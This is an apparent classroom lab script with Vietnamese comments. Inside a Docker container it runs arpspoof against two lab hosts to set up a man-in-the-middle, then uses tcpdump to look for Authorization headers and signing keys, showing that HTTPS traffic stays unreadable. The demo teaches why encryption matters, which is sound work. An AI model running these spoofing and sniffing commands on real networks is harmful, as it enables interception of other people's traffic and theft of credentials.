#!/bin/sh
# Chạy script này BÊN TRONG container arp-attacker
# docker exec -it arp-attacker sh attack.sh

SERVER_IP="10.20.0.10"
CLIENT_IP="10.20.0.20"

echo ""
echo "════════════════════════════════════════════"
echo "   ARP POISONING DEMO — ATTACKER SIDE"
echo "════════════════════════════════════════════"

# ── Bước 1: xem ARP cache hiện tại (chưa poison) ─────────────────
echo ""
echo "[1/3] ARP cache hiện tại (chưa bị poison):"
arp -n

# ── Bước 3: bật IP forwarding ─────────────────────────────────────
echo ""
echo "[2/3] Kiểm tra IP forwarding..."
echo "     ip_forward = $(cat /proc/sys/net/ipv4/ip_forward)"

# ── Bước 4: gửi ARP Reply giả liên tục ───────────────────────────
echo ""
echo "[3/3] Bắt đầu ARP Poisoning..."
echo "     → Nói với client  ($CLIENT_IP): MAC của server là của TÔI"
echo "     → Nói với server  ($SERVER_IP): MAC của client là của TÔI"
echo ""

# Gửi ARP Reply giả cho cả 2 phía (chạy ngầm)
arpspoof -i eth0 -t "$CLIENT_IP" "$SERVER_IP" > /dev/null 2>&1 &
SPOOF1=$!
arpspoof -i eth0 -t "$SERVER_IP" "$CLIENT_IP" > /dev/null 2>&1 &
SPOOF2=$!

echo "✅  Poisoning đang chạy (PID $SPOOF1, $SPOOF2)"
echo ""
echo "════════════════════════════════════════════"
echo "   NGHE LÉN TRAFFIC (tcpdump)"
echo "   Ctrl+C để dừng"
echo "════════════════════════════════════════════"
echo ""

# ── Bước 4: chứng minh HTTPS bảo vệ dữ liệu ──────────────────────
echo ""
echo "════════════════════════════════════════════"
echo "   CHỨNG MINH: HTTPS BẢO VỆ CHỐNG ARP POISONING"
echo "════════════════════════════════════════════"
echo ""
echo "📊 Đếm số packets đang đi qua (15 giây)..."
PACKET_COUNT=$(timeout 15 tcpdump -i eth0 -c 100 "tcp port 3443" 2>/dev/null | wc -l)
echo "   ✅ Đã chặn được $PACKET_COUNT packets"
echo ""
echo "🔍 Thử đọc Authorization header (như HTTP demo)..."
echo "   Tìm kiếm 'Authorization' trong traffic..."
timeout 15 tcpdump -i eth0 -A -c 50 "tcp port 3443" 2>/dev/null | grep -i "authorization" || echo "   ❌ KHÔNG TÌM THẤY - dữ liệu đã bị mã hóa!"
echo ""
echo "🔍 Thử đọc secret key trong response..."
echo "   Tìm kiếm 'signing-key' trong traffic..."
timeout 15 tcpdump -i eth0 -A -c 50 "tcp port 3443" 2>/dev/null | grep -i "signing-key" || echo "   ❌ KHÔNG TÌM THẤY - dữ liệu đã bị mã hóa!"
echo ""
echo "🔐 Đây là traffic thực tế bị chặn (encrypted):"
echo "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
timeout 8 tcpdump -i eth0 -X -c 3 "tcp port 3443 and (tcp[tcpflags] & tcp-push != 0)" 2>/dev/null | head -40
echo "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
echo "⬆️  Chỉ thấy ký tự vô nghĩa - không thể đọc được Authorization, token, hay secret!"
echo ""
echo "════════════════════════════════════════════"
echo "KẾT LUẬN:"
echo "  ✅ ARP Poisoning THÀNH CÔNG (traffic đi qua attacker)"
echo "  ✅ HTTPS/TLS BẢO VỆ (không đọc được plaintext)"
echo "  📌 So sánh với HTTP demo để thấy sự khác biệt!"
echo "════════════════════════════════════════════"

# Cleanup khi Ctrl+C
trap "kill $SPOOF1 $SPOOF2 2>/dev/null; echo 'Stopped.'" INT TERM
wait
